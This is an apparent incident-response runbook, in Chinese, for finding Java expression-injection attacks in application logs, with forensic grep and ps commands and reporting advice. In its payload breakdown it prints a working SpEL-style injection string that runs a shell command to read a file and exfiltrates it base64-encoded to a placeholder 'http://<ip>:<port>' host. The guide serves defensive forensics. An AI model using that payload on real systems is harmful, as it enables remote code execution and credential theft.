# 应用层注入：主机侧全干净的另一种「被入侵」

`s hunt` 类主机层采集器按「落地文件/进程/账户」判分。攻击若全程走 HTTP，**磁盘上不会出现任何新文件**，主机层永远是次 CRITICAL。判「未发现入侵」之前必须扫应用日志。

## 先分清是 SSRF 还是表达式注入

| 痕迹 | 平面 | 特征 |
|---|---|---|
| 应用把外部 URL 拿去做请求 | SSRF | 出网连接指向 `1u.ms`/`rbndr.us`/`nip.io`/`webhook.site`，feign 报 `Connect timed out` |
| 请求参数里的字符串被当表达式执行 | EL/SpEL/OGNL 注入 | 日志里出现 `''.getClass().forName(...)`、`Runtime.getRuntime().exec`、`newInstance('http://...')` |
| 参数值成了 shell 命令 | 命令注入 | `;`/`$(...)`/`|` 直接出现在业务参数里，日志里有 `sh -c` |

## 表达式注入的取证：去哪个文件里找

Java 服务的业务异常常被一个 `ErrorVisitAspect` 类整包打印，**整个 POST 请求体都落在 error.log 里**（包括攻击者塞的表达式）。所以：

```
grep -c "getClass().forName"  <svc>/error.log           # 注入次数，>0 即已尝试执行
grep -c "Runtime.getRuntime().exec" <svc>/*.log        # 强特征
grep -o "访问接口\[/[a-z:_]*\]" <svc>/error.log | sort | uniq -c   # 哪个接口被注入
```

- 日志路径从进程 fd 反查，不凭经验拼：`ls -l /proc/<pid>/fd | grep '\.log'`。本类服务形如
  `/opt/app/log/<product>/<svc>/<port>/{access,error,request}.log`。
- 判读：`ErrorVisitAspect` 里那条 `访问接口[/strategy]出错` 后面跟的 `参数[{headers:…,body:{…}}]` 就是注入点原文。**不要把整包大 blob 抄进报告**，用 `grep -o` 拆字段取三样：发起 IP、外联目标、执行的命令。
- 「表达式求值失败」条数（`Error while evaluating expression`）与「注入尝试」条数要分开报：前者只能证明**试过**，后者（有 `sh -c` 子进程存活）才能证明**执行过**。

## 「正在发生」的硬证据：挂挂在业务进程下的 `sh -c` 子进程

GC 不会回收这些子进程，它们会带着不同的 `etime` 一直挂着。

```
ps -eo pid,ppid,etime,args | grep '[h]ead -c '
ps -eo args | grep -c '[h]ead -c '     # 越积越多 = 逐次 exec，不是定时任务
cat /proc/loadavg                      # 从 0.3 爬升到 4.9 是最好的旁证
```

为什么不能当定时任务：父进程是业务 Java 进程（`ppid` == 该 JVM），`crontab`/`systemd` 里查无此条，`bash_history` 也是 0。定时任务会有固定间隔和稳定个数，这里只有「每一轮注入多一条、越积越多」。

## 攻击载荷拆解（Java 表达式注入的典型形态）

```
''.getClass().forName('java.net.URL')        // Class.forName 绕开静态引用
  .getConstructor(''.getClass()).newInstance('http://<ip>:<port>/x?d='.concat(
     getClass().forName('java.util.Base64').getMethod('getEncoder')        // 把外传内容 base64
     .invoke(null).encodeToString(
       getClass().forName('java.util.Scanner')                             // 读命令 stdout
       .getConstructor(getClass().forName('java.io.InputStream')).newInstance(
         getClass().forName('java.lang.Runtime').getMethod('exec', ''.getClass())
         .invoke(getClass().forName('java.lang.Runtime').getMethod('getRuntime').invoke(null),
                 '/bin/sh -c head -c 3000 <目标文件>').getInputStream())
       .useDelimiter('\\A').next().getBytes()
     )
  )).getContent() != null ? '…' : 'exfilbad'
```

判读要点：
- 这是 **OOB（带外）** 型载荷 —— 响应里看不到结果，只能用 `getContent() != null` 之类的布尔吐到一个对象 ID 字段里（如 `signPersonList`）。**日志外传 URL 就是唯一的可观测点**。
- `exfilbad` 这类字面量是轰针：出现它就说明表达式求值到了那一支。计数但不要把它当成「数据已泄露」的定论。
- **外传递址目标是不可达的**：目标机连不上那个 IP:port 不代表没读文件——文件内容已经在服务器上被读进内存了。只能说「外传完成度无法判定」；不要写「未泄露」。

## 被读走的文件 = 必轮换的凭据（不是加固项，是 P0）

表达式里的 `head -c 3000 <file>` 说明攻击者已拿到该文件内容。要按文件内容列轮换清单：

- `*.json` 里的 PM2 配置 → 含 `-Dxxx.password=` / 数据源凭据；
- `/proc/self/environ` → JVM 进程环境变量里的所有密钥（`base64 -w0` 直接整块拿走）；
- 入库检查：配置文件里的密码/密钥/DB 地址全部按已泄露处理。

## 报告口径

- 结论写「⚠️ 已失陷（正在/刚被利用）」或「已失陷，当前暂停」，不要写「脆弱性」或「建议」。
- 先给**时间线**（按分钟聚合命中次数），让用户自己看攻击节奏；再给入口（接口 + 参数名 + 是否鉴权）；再给已执行命令列表（`sort | uniq -c`）；最后才给 P0/P1/P2。
- 区分两件容易混淆的事：**入口还在不在**（攻击者下次还能进来）与**载荷执行过没有**（已执行 = 已失陷）。两者结论不同、处置也不同。
- 所有 `grep` 打 access/error 日志一律带 `-a`（日志里混过乱码时普通 `grep` 只回 `Binary file … matches`，拿不到时间戳）。
